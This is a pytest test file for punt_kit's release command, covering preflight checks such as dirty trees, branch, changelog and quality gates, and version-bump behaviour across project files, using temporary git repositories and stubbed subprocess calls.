"""Tests for release command."""

from __future__ import annotations

import datetime
import inspect
import json
import os
import re
import shutil
import subprocess
import threading
import time
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path as _Path
from typing import TYPE_CHECKING, Protocol, cast
from unittest.mock import MagicMock

import pytest

from punt_kit import release
from punt_kit.detect import detect
from punt_kit.detected_project import ProjectInfo
from punt_kit.phases.phase02_version_bump import Phase2VersionBump
from punt_kit.phases.phase03_build import Phase3Build
from punt_kit.phases.phase04_release_pr import Phase4ReleasePr
from punt_kit.phases.phase05_tag import Phase5Tag
from punt_kit.phases.phase07_github_release import Phase7GithubRelease
from punt_kit.phases.phase08_verify_pypi import Phase8VerifyPypi
from punt_kit.phases.phase09_post_release import Phase9PostRelease
from punt_kit.phases.phase10_propagate import (
    InstallAllPropagator,
    MarketplacePropagator,
)
from punt_kit.phases.phase10_website import WebsitePropagator
from punt_kit.phases.phase11_checks import MarketplacePinCheck
from punt_kit.phases.phase11_verify import Phase11Verify
from punt_kit.phases.shared import check_window as check_window_mod
from punt_kit.phases.shared import gh as gh_mod
from punt_kit.phases.shared import timeouts
from punt_kit.phases.shared.ci_run import TagRunSelector
from punt_kit.phases.shared.entry_matcher import EntryMatcher
from punt_kit.phases.shared.errors import ReleaseError, RemoteLookupError
from punt_kit.phases.shared.gh import RequiredChecksWaiter
from punt_kit.phases.shared.git import GitWorkspace
from punt_kit.phases.shared.github_repo import GithubRepo
from punt_kit.phases.shared.install_urls import InstallUrlRecognizer
from punt_kit.phases.shared.phase_order import PhaseOrder
from punt_kit.phases.shared.pin_currency import PinCurrency
from punt_kit.phases.shared.pipeline import ReleasePipeline
from punt_kit.phases.shared.pr_merge import PrMerger
from punt_kit.phases.shared.pr_threads import PrThreadResolver
from punt_kit.phases.shared.project_info import ReleaseProject
from punt_kit.phases.shared.readme_sha import ReadmeShaPin
from punt_kit.phases.shared.release_metadata import PinTarget
from punt_kit.phases.shared.repo_slug import RepoSlug
from punt_kit.phases.shared.siblings import SiblingRepo
from punt_kit.phases.shared.skips import (
    GITHUB_ABSENT_SKIP,
    RESUMED_PAST_BUILD_SKIP,
    SkipRecorder,
)

# Seams: release.py's underscore names are its monkeypatch surface. The `_phaseN`
# wrappers, `_pr_merge`, `_run`, `_wait_for_required_checks`, `_propagate_*`,
# `_run_phases_9_10` and `_reset_propagation_siblings` are private on purpose:
# tests rebind them on the module (`monkeypatch.setattr(release, ...)`) and the
# phases reach them only by bare name, so a test must call the same objects.
# `_get_project_version` is a pure helper tested directly (the phase names live
# in `PhaseOrder`, imported above);
# `_interrupted` is the module-level Event the signal handler owns.
from punt_kit.release import (
    _get_project_version,  # pyright: ignore[reportPrivateUsage]
    _phase1_preflight,  # pyright: ignore[reportPrivateUsage]
    _phase2_version_bump,  # pyright: ignore[reportPrivateUsage]
    _phase4_release_pr,  # pyright: ignore[reportPrivateUsage]
    _phase6_ci_wait,  # pyright: ignore[reportPrivateUsage]
    _phase9_post_release,  # pyright: ignore[reportPrivateUsage]
    _phase10_propagate,  # pyright: ignore[reportPrivateUsage]
    _phase11_verify,  # pyright: ignore[reportPrivateUsage]
    _pr_merge,  # pyright: ignore[reportPrivateUsage]
    _propagate_install_all,  # pyright: ignore[reportPrivateUsage]
    _propagate_marketplace,  # pyright: ignore[reportPrivateUsage]
    _propagate_website,  # pyright: ignore[reportPrivateUsage]
    _reset_propagation_siblings,  # pyright: ignore[reportPrivateUsage]
    _run,  # pyright: ignore[reportPrivateUsage]
    _run_phases_9_10,  # pyright: ignore[reportPrivateUsage]
    _wait_for_required_checks,  # pyright: ignore[reportPrivateUsage]
    run_release,
)
from tests.harness.fault_ops import (
    CompletedProcessSpec,
    FaultInjectingOps,
    FaultRule,
    RunFn,
)
from tests.helpers import (
    bump as _bump,
)
from tests.helpers import (
    commit_all as _commit_all,
)
from tests.helpers import (
    fake_get_github_repo as _fake_get_github_repo,
)
from tests.helpers import (
    fake_which as _fake_which,
)
from tests.helpers import (
    fault_ops as _fault_ops,
)
from tests.helpers import (
    flat as _flat,
)
from tests.helpers import (
    git as _git,
)
from tests.helpers import (
    git_out as _git_out,
)
from tests.helpers import (
    init_git_repo as _init_git_repo,
)
from tests.helpers import (
    make_release_project as _make_release_project,
)
from tests.helpers import (
    make_sibling as _make_sibling,
)
from tests.helpers import (
    project_with_origin as _project_with_origin,
)
from tests.helpers import (
    uv_receipt,
)

if TYPE_CHECKING:
    from collections.abc import Callable, Iterator, Sequence
    from pathlib import Path


@pytest.fixture(autouse=True)
def skips(monkeypatch: pytest.MonkeyPatch) -> SkipRecorder:
    """Install a fresh skip recorder as the release module's own for each test.

    ``release`` keeps one recorder for the whole process; a test that records a
    skip would otherwise leak the notice into the next test's summary recap.
    Tests that assert on recorded skips take this fixture by name.
    """
    recorder = SkipRecorder(ops=_fault_ops())
    monkeypatch.setattr(release, "_skips", recorder)
    return recorder


@pytest.fixture(autouse=True)
def isolate_interrupted_event() -> Iterator[None]:
    """Clear the shared interrupt event around every test so check polling does
    not inherit a stop requested by another test.
    """
    release.interrupt_event().clear()
    yield
    release.interrupt_event().clear()


def _recording_run(recorded: list[list[str]], prefix: list[str]) -> RunFn:
    """The real ``_run``, appending every command that starts with ``prefix``."""

    def run(
        cmd: list[str],
        *,
        cwd: str | None = None,
        timeout: int = timeouts.DEFAULT_RUN,
        check: bool = True,
        capture: bool = True,
        errors: str = "strict",
    ) -> subprocess.CompletedProcess[str]:
        if cmd[: len(prefix)] == prefix:
            recorded.append(cmd)
        return _run(cmd, cwd=cwd, timeout=timeout, check=check, capture=capture)

    return run


def _init_git_repo_with_bare_remote(path: Path, remote: Path) -> None:
    """Initialize a git repo whose ``origin`` is a separate bare remote.

    ``_init_git_repo`` points ``origin`` at the same directory as the
    working copy — a local ref is then visible via ``git ls-remote``
    without any push actually happening, which makes it unsuitable for
    testing push-failure/resume behavior. A genuinely separate remote is
    required so ``ls-remote`` reflects only what was actually pushed.
    """
    d = str(path)
    subprocess.run(
        ["git", "init", "--bare", str(remote)], check=True, capture_output=True
    )
    _git(["init", "-b", "main"], cwd=d)
    _git(["config", "user.email", "test@test.com"], cwd=d)
    _git(["config", "user.name", "Test"], cwd=d)
    (path / ".gitkeep").write_text("")
    _git(["add", "."], cwd=d)
    _git(["commit", "-m", "init"], cwd=d)
    _git(["remote", "add", "origin", str(remote)], cwd=d)
    _git(["push", "-u", "origin", "main"], cwd=d)


# --- phase 1 preflight ---


def test_preflight_fails_dirty_tree(tmp_path: Path) -> None:
    """Pre-flight fails with uncommitted changes."""
    root = _make_release_project(tmp_path)
    (root / "dirty.txt").write_text("dirty")
    _git(["add", "dirty.txt"], cwd=str(root))

    info = detect(root)

    with pytest.raises(ReleaseError, match=r"Working tree is not clean"):
        _phase1_preflight(info, dry_run=False)


def test_preflight_daemon_mutable_only_dirt_names_stash_command(
    tmp_path: Path,
) -> None:
    """Only a daemon-rewritten settings file dirty → actionable stash hint.

    ``.punt-labs/vox/vox.md`` is daemon-mutable shared config under
    standards/punt-labs-dir.md PLD-7. When it is the
    *only* dirty path, the failure names the exact stash-push command and
    the post-release pop step instead of the generic dirty-tree dump.
    """
    root = _make_release_project(tmp_path)
    vox_dir = root / ".punt-labs" / "vox"
    vox_dir.mkdir(parents=True)
    (vox_dir / "vox.md").write_text("voice: alloy\n")
    d = str(root)
    _git(["add", ".punt-labs"], cwd=d)
    _git(["commit", "-m", "add vox settings"], cwd=d)
    _git(["fetch", "origin"], cwd=d)

    (vox_dir / "vox.md").write_text("voice: nova\n")

    info = detect(root)

    with pytest.raises(ReleaseError) as exc_info:
        _phase1_preflight(info, dry_run=False)

    msg = str(exc_info.value)
    assert "git stash push -- .punt-labs/vox/vox.md" in msg
    assert "git stash pop --index" in msg
    assert "commit it instead" in msg
    assert "running vox session can rewrite this file again" in msg


def test_preflight_daemon_only_dirt_with_untracked_reports_both(
    tmp_path: Path,
) -> None:
    """Daemon-only dirt plus an untracked file reports both in one failure.

    ``ops.fail`` raises immediately — a daemon-only-dirty message that
    omitted the untracked file would send the operator through a stash
    only to hit a second, invisible failure on the very next run. Both
    problems must be visible from the first failure.
    """
    root = _make_release_project(tmp_path)
    vox_dir = root / ".punt-labs" / "vox"
    vox_dir.mkdir(parents=True)
    (vox_dir / "vox.md").write_text("voice: alloy\n")
    d = str(root)
    _git(["add", ".punt-labs"], cwd=d)
    _git(["commit", "-m", "add vox settings"], cwd=d)
    _git(["fetch", "origin"], cwd=d)

    (vox_dir / "vox.md").write_text("voice: nova\n")
    (root / "stray.txt").write_text("stray")

    info = detect(root)

    with pytest.raises(ReleaseError) as exc_info:
        _phase1_preflight(info, dry_run=False)

    msg = str(exc_info.value)
    assert "git stash push -- .punt-labs/vox/vox.md" in msg
    assert "Untracked files are also present" in msg
    assert "stray.txt" in msg


def test_preflight_daemon_stash_pop_index_preserves_staged_state(
    tmp_path: Path,
) -> None:
    """The advised stash/pop commands round-trip a *staged* settings change.

    A bare ``git stash pop`` restores file content but not staged status —
    silently turning a staged settings change into an unstaged one. This
    drives the exact commands the message recommends and asserts the file
    comes back staged, proving ``--index`` does what it's there for.
    """
    root = _make_release_project(tmp_path)
    vox_dir = root / ".punt-labs" / "vox"
    vox_dir.mkdir(parents=True)
    (vox_dir / "vox.md").write_text("voice: alloy\n")
    d = str(root)
    _git(["add", ".punt-labs"], cwd=d)
    _git(["commit", "-m", "add vox settings"], cwd=d)
    _git(["fetch", "origin"], cwd=d)

    (vox_dir / "vox.md").write_text("voice: nova\n")
    _git(["add", ".punt-labs/vox/vox.md"], cwd=d)

    info = detect(root)

    with pytest.raises(ReleaseError) as exc_info:
        _phase1_preflight(info, dry_run=False)

    msg = str(exc_info.value)
    assert "git stash pop --index" in msg

    _git(["stash", "push", "--", ".punt-labs/vox/vox.md"], cwd=d)
    assert _git_out(["status", "--porcelain"], cwd=d) == ""

    _git(["stash", "pop", "--index"], cwd=d)
    status = _git_out(["status", "--porcelain", "--", ".punt-labs/vox/vox.md"], cwd=d)
    assert status == "M  .punt-labs/vox/vox.md"


def test_preflight_mixed_daemon_and_other_dirt_keeps_generic_shape(
    tmp_path: Path,
) -> None:
    """Daemon-mutable dirt mixed with unrelated dirt keeps the generic message.

    The operator still has real cleanup to do beyond stashing vox.md, so the
    failure keeps the original "Working tree is not clean" shape — but it
    still names which paths are daemon-mutable so the stash step isn't
    rediscovered by hand once the rest is cleaned up.
    """
    root = _make_release_project(tmp_path)
    vox_dir = root / ".punt-labs" / "vox"
    vox_dir.mkdir(parents=True)
    (vox_dir / "vox.md").write_text("voice: alloy\n")
    d = str(root)
    _git(["add", ".punt-labs"], cwd=d)
    _git(["commit", "-m", "add vox settings"], cwd=d)
    _git(["fetch", "origin"], cwd=d)

    (vox_dir / "vox.md").write_text("voice: nova\n")
    (root / "README.md").write_text("# test-pkg\n\nunrelated edit\n")

    info = detect(root)

    with pytest.raises(ReleaseError) as exc_info:
        _phase1_preflight(info, dry_run=False)

    msg = str(exc_info.value)
    assert "Working tree is not clean:" in msg
    assert "README.md" in msg
    assert ".punt-labs/vox/vox.md" in msg
    assert "git stash push -- .punt-labs/vox/vox.md" in msg
    assert "git stash pop --index" in msg
    assert "commit it" in msg
    assert "running vox session can rewrite this file again" in msg


def test_preflight_clean_tree_with_daemon_file_unmodified_passes(
    tmp_path: Path,
) -> None:
    """A committed, unmodified vox.md does not trip the dirty-tree gate.

    The daemon-mutable allowance only changes the *message* on failure — a
    clean tree (vox.md present but not currently dirty) must still pass
    exactly as before.
    """
    root = _make_release_project(tmp_path)
    vox_dir = root / ".punt-labs" / "vox"
    vox_dir.mkdir(parents=True)
    (vox_dir / "vox.md").write_text("voice: alloy\n")
    d = str(root)
    _git(["add", ".punt-labs"], cwd=d)
    _git(["commit", "-m", "add vox settings"], cwd=d)
    _git(["fetch", "origin"], cwd=d)

    info = detect(root)

    # Should not raise — dry_run skips quality gates.
    _phase1_preflight(info, dry_run=True)


def test_preflight_fails_untracked_file(tmp_path: Path) -> None:
    """Pre-flight fails when there is an untracked file.

    dry_run=True skips the quality gates so the failure is attributable
    to the untracked-file check itself, not to gates failing in the
    scratch project.
    """
    root = _make_release_project(tmp_path)
    (root / "untracked.txt").write_text("untracked")

    info = detect(root)

    with pytest.raises(ReleaseError, match="[Uu]ntracked"):
        _phase1_preflight(info, dry_run=True)


def test_preflight_fails_wrong_branch(tmp_path: Path) -> None:
    """Pre-flight fails when not on main branch."""
    root = _make_release_project(tmp_path)
    _git(["checkout", "-b", "feature"], cwd=str(root))

    info = detect(root)

    with pytest.raises(
        ReleaseError, match=r"Must be on main branch \(currently on 'feature'\)"
    ):
        _phase1_preflight(info, dry_run=False)


def test_preflight_fails_empty_unreleased(tmp_path: Path) -> None:
    """Pre-flight fails when [Unreleased] is empty."""
    root = _make_release_project(tmp_path)
    (root / "CHANGELOG.md").write_text(
        "# Changelog\n\n## [Unreleased]\n\n## [0.1.0] - 2026-01-01\n"
    )
    d = str(root)
    _git(["add", "."], cwd=d)
    _git(["commit", "-m", "empty changelog"], cwd=d)
    _git(["fetch", "origin"], cwd=d)

    info = detect(root)

    with pytest.raises(ReleaseError, match=r"nothing to release"):
        _phase1_preflight(info, dry_run=False)


@pytest.mark.parametrize(
    ("changelog", "message"),
    [
        pytest.param(
            "# Changelog\n\n## [Unreleased]\n\n### Added\n\n### Fixed\n\n"
            "## [0.1.0] - 2026-01-01\n",
            r"nothing to release",
            id="headings-only",
        ),
        pytest.param(
            "# Changelog\n\n## [Unreleased]\n\n<!-- nothing yet -->\n\n"
            "## [0.1.0] - 2026-01-01\n",
            r"nothing to release",
            id="comment-only",
        ),
        pytest.param(
            "# Changelog\n\n## [0.1.0] - 2026-01-01\n\n- Initial\n",
            r"No \[Unreleased\] section in CHANGELOG\.md",
            id="no-unreleased-section",
        ),
    ],
)
def test_preflight_rejects_a_changelog_with_nothing_to_release(
    tmp_path: Path, changelog: str, message: str
) -> None:
    root = _make_release_project(tmp_path)
    (root / "CHANGELOG.md").write_text(changelog)
    d = str(root)
    _git(["add", "."], cwd=d)
    _git(["commit", "-m", "changelog without entries"], cwd=d)
    _git(["fetch", "origin"], cwd=d)

    with pytest.raises(ReleaseError, match=message):
        _phase1_preflight(detect(root), dry_run=False)


def test_preflight_passes_clean(tmp_path: Path) -> None:
    """Pre-flight passes for clean project on main."""
    root = _make_release_project(tmp_path)

    info = detect(root)

    # Should not raise — dry_run skips quality gates
    _phase1_preflight(info, dry_run=True)


def test_preflight_python_prefers_make_check_when_makefile_exists(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Python quality gate runs `make check` when the project has a Makefile.

    Mirrors the Go branch's behavior: a project with optional
    heavy extras (e.g. a `[display]` extra) knows how to gate itself via its
    own Makefile, so the bare `uv run mypy`/`pyright` sequence — which reports
    false errors against the base wheel env — must not run.
    """

    root = _make_release_project(tmp_path)
    (root / "Makefile").write_text("check:\n\techo ok\n")
    d = str(root)
    _git(["add", "Makefile"], cwd=d)
    _git(["commit", "-m", "add makefile"], cwd=d)
    _git(["fetch", "origin"], cwd=d)

    info = detect(root)

    gate_calls: list[list[str]] = []

    def fake_run(
        cmd: list[str],
        *,
        cwd: str | None = None,
        timeout: int = timeouts.DEFAULT_RUN,
        check: bool = True,
        capture: bool = True,
        errors: str = "strict",
    ) -> subprocess.CompletedProcess[str]:
        if cmd and cmd[0] in ("make", "uv"):
            gate_calls.append(cmd)
            return subprocess.CompletedProcess(cmd, 0, stdout="", stderr="")
        return _run(cmd, cwd=cwd, timeout=timeout, check=check, capture=capture)

    monkeypatch.setattr(release, "_run", fake_run)

    _phase1_preflight(info, dry_run=False)

    assert gate_calls == [["make", "check"]]


def test_preflight_python_falls_back_to_hardcoded_gates_without_makefile(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Without a Makefile, the Python branch keeps running the hardcoded gates."""

    root = _make_release_project(tmp_path)
    assert not (root / "Makefile").exists()

    info = detect(root)

    gate_calls: list[list[str]] = []

    def fake_run(
        cmd: list[str],
        *,
        cwd: str | None = None,
        timeout: int = timeouts.DEFAULT_RUN,
        check: bool = True,
        capture: bool = True,
        errors: str = "strict",
    ) -> subprocess.CompletedProcess[str]:
        if cmd and cmd[0] in ("make", "uv"):
            gate_calls.append(cmd)
            return subprocess.CompletedProcess(cmd, 0, stdout="", stderr="")
        return _run(cmd, cwd=cwd, timeout=timeout, check=check, capture=capture)

    monkeypatch.setattr(release, "_run", fake_run)

    _phase1_preflight(info, dry_run=False)

    assert gate_calls == [
        ["uv", "run", "ruff", "check", "src/", "tests/"],
        ["uv", "run", "ruff", "format", "--check", "src/", "tests/"],
        ["uv", "run", "mypy", "src/", "tests/"],
        ["uv", "run", "pyright", "src/", "tests/"],
        ["uv", "run", "pytest", "tests/", "-v"],
    ]


def test_preflight_python_make_check_failure_aborts_phase(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
) -> None:
    """A non-zero `make check` aborts the phase instead of reporting success."""

    root = _make_release_project(tmp_path)
    (root / "Makefile").write_text("check:\n\techo ok\n")
    d = str(root)
    _git(["add", "Makefile"], cwd=d)
    _git(["commit", "-m", "add makefile"], cwd=d)
    _git(["fetch", "origin"], cwd=d)

    info = detect(root)

    def fake_run(
        cmd: list[str],
        *,
        cwd: str | None = None,
        timeout: int = timeouts.DEFAULT_RUN,
        check: bool = True,
        capture: bool = True,
        errors: str = "strict",
    ) -> subprocess.CompletedProcess[str]:
        if cmd and cmd[0] in ("make", "uv"):
            return subprocess.CompletedProcess(cmd, 1, stdout="", stderr="lint failed")
        return _run(cmd, cwd=cwd, timeout=timeout, check=check, capture=capture)

    monkeypatch.setattr(release, "_run", fake_run)

    with pytest.raises(ReleaseError, match="Quality gate failed: make check"):
        _phase1_preflight(info, dry_run=False)

    assert "All quality gates passed" not in capsys.readouterr().out


def test_preflight_fails_actionably_when_git_fetch_origin_fails(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """A non-zero `git fetch origin` (network failure) must abort with a diagnosis.

    ``fetch.returncode != 0`` is handled in phase01_preflight.py; this test
    forces that branch.
    """

    root = _make_release_project(tmp_path)
    info = detect(root)

    def fake_run(
        cmd: list[str],
        *,
        cwd: str | None = None,
        timeout: int = timeouts.DEFAULT_RUN,
        check: bool = True,
        capture: bool = True,
        errors: str = "strict",
    ) -> subprocess.CompletedProcess[str]:
        if cmd[:3] == ["git", "fetch", "origin"]:
            return subprocess.CompletedProcess(
                cmd, 1, stdout="", stderr="fatal: unable to access origin"
            )
        return _run(cmd, cwd=cwd, timeout=timeout, check=check, capture=capture)

    monkeypatch.setattr(release, "_run", fake_run)

    with pytest.raises(ReleaseError, match="git fetch origin failed"):
        _phase1_preflight(info, dry_run=False)


def test_preflight_quality_gate_timeout_surfaces_as_diagnosed_exit(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
) -> None:
    """A hung `make check` (a wedge, not a failure) must diagnose, not traceback.

    Phase 1's quality gate opts into the QUALITY_GATE budget; a non-zero
    exit is covered elsewhere, and this test forces the TimeoutExpired path
    at this specific call site.
    """

    root = _make_release_project(tmp_path)
    (root / "Makefile").write_text("check:\n\techo ok\n")
    d = str(root)
    _git(["add", "Makefile"], cwd=d)
    _git(["commit", "-m", "add makefile"], cwd=d)
    _git(["fetch", "origin"], cwd=d)

    hung_cmd = ["make", "check"]

    def fake_run(
        cmd: list[str],
        *,
        cwd: str | None = None,
        timeout: int = timeouts.DEFAULT_RUN,
        check: bool = True,
        capture: bool = True,
        errors: str = "strict",
    ) -> subprocess.CompletedProcess[str]:
        if cmd == hung_cmd:
            raise subprocess.TimeoutExpired(cmd, timeout)
        return _run(cmd, cwd=cwd, timeout=timeout, check=check, capture=capture)

    monkeypatch.setattr(release, "_run", fake_run)

    with pytest.raises(SystemExit) as exc_info:
        run_release(str(root), version="0.2.0", dry_run=False)

    assert exc_info.value.code == 1
    normalized = " ".join(capsys.readouterr().out.split())
    assert "make check" in normalized
    assert f"{timeouts.QUALITY_GATE}s" in normalized
    assert "phase 1 (preflight)" in normalized
    assert "--resume-from preflight" in normalized


def test_preflight_go_quality_gate_failure_aborts_phase(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """A non-zero `go test -race` aborts the phase, parallel to the Python case.

    The Python `make check` failure test has no Go-language sibling, so
    the Go branch (phase01_preflight.py) needs its own failure-path test.
    """

    root = tmp_path / "go-proj"
    root.mkdir()
    _init_git_repo(root)
    (root / "go.mod").write_text("module github.com/punt-labs/test-go\n\ngo 1.25.0\n")
    (root / "main.go").write_text("package main\n\nfunc main() {}\n")
    (root / "CHANGELOG.md").write_text(
        "# Changelog\n\n## [Unreleased]\n\n### Added\n\n- New feature\n"
    )
    workflows_dir = root / ".github" / "workflows"
    workflows_dir.mkdir(parents=True)
    (workflows_dir / "release.yml").write_text("")
    d = str(root)
    _git(["add", "."], cwd=d)
    _git(["commit", "-m", "scaffold"], cwd=d)
    _git(["tag", "v0.1.0"], cwd=d)
    _git(["fetch", "origin"], cwd=d)

    info = detect(root)
    assert not (root / "Makefile").exists()

    def fake_run(
        cmd: list[str],
        *,
        cwd: str | None = None,
        timeout: int = timeouts.DEFAULT_RUN,
        check: bool = True,
        capture: bool = True,
        errors: str = "strict",
    ) -> subprocess.CompletedProcess[str]:
        if cmd[:2] == ["go", "test"]:
            return subprocess.CompletedProcess(
                cmd, 1, stdout="", stderr="race detected"
            )
        if cmd[:2] == ["go", "vet"]:
            return subprocess.CompletedProcess(cmd, 0, stdout="", stderr="")
        return _run(cmd, cwd=cwd, timeout=timeout, check=check, capture=capture)

    monkeypatch.setattr(release, "_run", fake_run)

    with pytest.raises(
        ReleaseError, match=r"Quality gate failed: go test -race \./\.\.\."
    ):
        _phase1_preflight(info, dry_run=False)

    assert "All quality gates passed" not in capsys.readouterr().out


# --- phase 2 version bump ---


@pytest.mark.parametrize("subdir", [False, True])
def test_version_bump_updates_all_files(tmp_path: Path, *, subdir: bool) -> None:
    """Version bump updates all version locations.

    Run against both layouts: the plugin.json bump is the one place where a
    stale repo-root path silently skips a file rather than failing, and a
    release that ships a plugin.json one version behind is invisible until a
    user's /plugin reports the wrong number.
    """
    root = _make_release_project(tmp_path, subdir=subdir)

    info = detect(root)

    _phase2_version_bump(info, "0.2.0", dry_run=False)

    # Check pyproject.toml
    content = (root / "pyproject.toml").read_text()
    assert 'version = "0.2.0"' in content

    # Check __init__.py
    init_path = root / "src" / "test_pkg" / "__init__.py"
    init_content = init_path.read_text()
    assert '__version__ = "0.2.0"' in init_content

    # Check plugin.json
    plugin_data = json.loads(info.plugin_manifest.read_text())
    assert plugin_data["version"] == "0.2.0"

    # Check install.sh VERSION pin
    install_content = (root / "install.sh").read_text()
    assert 'VERSION="0.2.0"' in install_content

    # README install URLs are NOT updated in Phase 2 — they are updated
    # by ReadmeShaPin.bump once the release squash-merge has landed, when
    # the SHA is known.

    # Check CHANGELOG.md
    cl = (root / "CHANGELOG.md").read_text()
    assert "## [0.2.0] - " in cl
    assert "## [Unreleased]" in cl


def test_version_bump_install_sh_no_version_pin(tmp_path: Path) -> None:
    """Version bump is a no-op for install.sh without VERSION pin."""
    root = _make_release_project(tmp_path)

    # Replace install.sh with an unpinned version
    (root / "install.sh").write_text(
        '#!/bin/sh\nPACKAGE="test-pkg"\nuv tool install --force "$PACKAGE"\n'
    )
    d = str(root)
    _git(["add", "."], cwd=d)
    _git(["commit", "-m", "unpin install.sh"], cwd=d)
    _git(["fetch", "origin"], cwd=d)

    info = detect(root)

    _phase2_version_bump(info, "0.2.0", dry_run=False)

    # install.sh should be unchanged (no VERSION to bump)
    install_content = (root / "install.sh").read_text()
    assert "VERSION" not in install_content


def test_version_bump_dry_run_no_changes(tmp_path: Path) -> None:
    """Dry run does not modify any files."""
    root = _make_release_project(tmp_path)

    info = detect(root)

    _phase2_version_bump(info, "0.2.0", dry_run=True)

    # Files should be unchanged
    content = (root / "pyproject.toml").read_text()
    assert 'version = "0.1.0"' in content


@pytest.mark.usefixtures("isolated_uv")
@pytest.mark.parametrize("resume", [False, True], ids=["fresh", "resume"])
def test_version_bump_locks_and_commits_workspace_members(
    tmp_path: Path, resume: bool
) -> None:
    root = _make_release_project(tmp_path)
    pyproject = root / "pyproject.toml"
    pyproject.write_text(
        pyproject.read_text().replace(
            "[project.scripts]",
            'dependencies = ["client==0.1.0", "service==0.1.0"]\n\n[project.scripts]',
        )
        + '\n[tool.uv.workspace]\nmembers = ["packages/*"]\n'
        + "[tool.uv.sources]\n"
        + "client = { workspace = true }\nservice = { workspace = true }\n"
    )
    manifests = [pyproject]
    for name in ("client", "service"):
        path = root / "packages" / name / "pyproject.toml"
        path.parent.mkdir(parents=True)
        path.write_text(f'[project]\nname = "{name}"\nversion = "0.1.0"\n')
        manifests.append(path)
    unmanaged = root / "packages" / "unmanaged" / "pyproject.toml"
    unmanaged.parent.mkdir()
    unmanaged_text = (
        '[project]\nname = "unmanaged"\nversion = "0.1.0"\n'
        '[tool.uv]\nmanaged = false\ndev-dependencies = ["client==0.1.0"]\n'
    )
    unmanaged.write_text(unmanaged_text)

    subprocess.run(["uv", "lock", "--offline"], cwd=root, check=True)
    _commit_all(root, "add workspace")
    info = detect(root)
    before = [path.read_bytes() for path in manifests]

    _phase2_version_bump(info, "0.2.0", dry_run=True)
    assert [path.read_bytes() for path in manifests] == before

    if resume:
        _git(["checkout", "-b", "release/v0.2.0"], cwd=str(root))
        for path in manifests[:2]:
            path.write_text(
                path.read_text().replace('version = "0.1.0"', 'version = "0.2.0"')
            )

    _phase2_version_bump(info, "0.2.0", dry_run=False)

    for path in manifests:
        assert 'version = "0.2.0"' in path.read_text()
    assert 'dependencies = ["client==0.2.0", "service==0.2.0"]' in pyproject.read_text()
    assert {str(path.relative_to(root)) for path in manifests} | {"uv.lock"} <= set(
        _commit_files(root)
    )
    assert str(unmanaged.relative_to(root)) not in _commit_files(root)
    assert unmanaged.read_text() == unmanaged_text
    subprocess.run(["uv", "lock", "--check", "--offline"], cwd=root, check=True)


def _commit_files(root: Path, ref: str = "HEAD") -> list[str]:
    """Return the files changed by a commit."""
    result = subprocess.run(
        ["git", "show", "--name-only", "--format=", ref],
        cwd=str(root),
        capture_output=True,
        text=True,
        check=True,
    )
    return [ln for ln in result.stdout.strip().splitlines() if ln]


def test_version_bump_commit_excludes_untracked(tmp_path: Path) -> None:
    """The release commit stages only the files the bump edits.

    An untracked file present at bump time must not be swept into the
    release commit (git add -A would capture it).
    """
    root = _make_release_project(tmp_path)
    (root / "stray-transcript.jsonl").write_text("{}\n")

    info = detect(root)
    _phase2_version_bump(info, "0.2.0", dry_run=False)

    committed = _commit_files(root)
    assert "stray-transcript.jsonl" not in committed
    assert "pyproject.toml" in committed
    assert "CHANGELOG.md" in committed

    # The stray file is still present and still untracked
    assert (root / "stray-transcript.jsonl").exists()
    status = subprocess.run(
        ["git", "status", "--porcelain", "--", "stray-transcript.jsonl"],
        cwd=str(root),
        capture_output=True,
        text=True,
        check=True,
    ).stdout
    assert status.startswith("??")


def test_version_bump_uv_lock_failure_diagnoses(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """A failing `uv lock` (network resolver op) must diagnose, not leak a
    raw CalledProcessError — the same risk class as `uv build` (Phase 3,
    already diagnosed)."""

    root = _make_release_project(tmp_path)
    (root / "uv.lock").write_text("# lock\n")
    d = str(root)
    _git(["add", "uv.lock"], cwd=d)
    _git(["commit", "-m", "add lock file"], cwd=d)
    _git(["fetch", "origin"], cwd=d)

    info = detect(root)

    def fake_run(
        cmd: list[str],
        *,
        cwd: str | None = None,
        timeout: int = timeouts.DEFAULT_RUN,
        check: bool = True,
        capture: bool = True,
        errors: str = "strict",
    ) -> subprocess.CompletedProcess[str]:
        if cmd == ["uv", "lock"]:
            return subprocess.CompletedProcess(
                cmd, 1, stdout="", stderr="error: failed to resolve dependencies"
            )
        return _run(cmd, cwd=cwd, timeout=timeout, check=check, capture=capture)

    monkeypatch.setattr(release, "_run", fake_run)

    with pytest.raises(ReleaseError, match="uv lock failed"):
        _phase2_version_bump(info, "0.2.0", dry_run=False)


def test_version_bump_uv_lock_failure_streams_real_output_to_terminal(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capfd: pytest.CaptureFixture[str]
) -> None:
    """The resolver's own error output must actually reach the terminal,
    not just get diagnosed — `capture=False` streams the child process's
    stdout/stderr directly, which the fake-`_run` version of this test
    above cannot prove (it never invokes a real subprocess at all).

    The `uv lock` call must use `capture=False`: its fail message says "see
    output above," which would point at output that was silently captured
    and never shown anywhere. This matches `uv build` (Phase 3) and the
    Phase 1 quality gates. This test drives
    a real subprocess (a fake `uv` script on `PATH` that fails `uv lock`
    specifically) so `capfd` — which captures at the OS file-descriptor
    level, unlike `capsys` — can observe what the terminal actually
    would.
    """

    root = _make_release_project(tmp_path)
    (root / "uv.lock").write_text("# lock\n")
    d = str(root)
    _git(["add", "uv.lock"], cwd=d)
    _git(["commit", "-m", "add lock file"], cwd=d)
    _git(["fetch", "origin"], cwd=d)

    fake_bin = tmp_path / "fakebin"
    fake_bin.mkdir()
    fake_uv = fake_bin / "uv"
    fake_uv.write_text(
        "#!/bin/sh\n"
        'if [ "$1" = "lock" ]; then\n'
        '  echo "error: failed to resolve dependencies for punt-kit" >&2\n'
        "  exit 1\n"
        "fi\n"
        "exit 0\n"
    )
    fake_uv.chmod(0o755)
    monkeypatch.setenv("PATH", f"{fake_bin}{os.pathsep}{os.environ['PATH']}")

    info = detect(root)
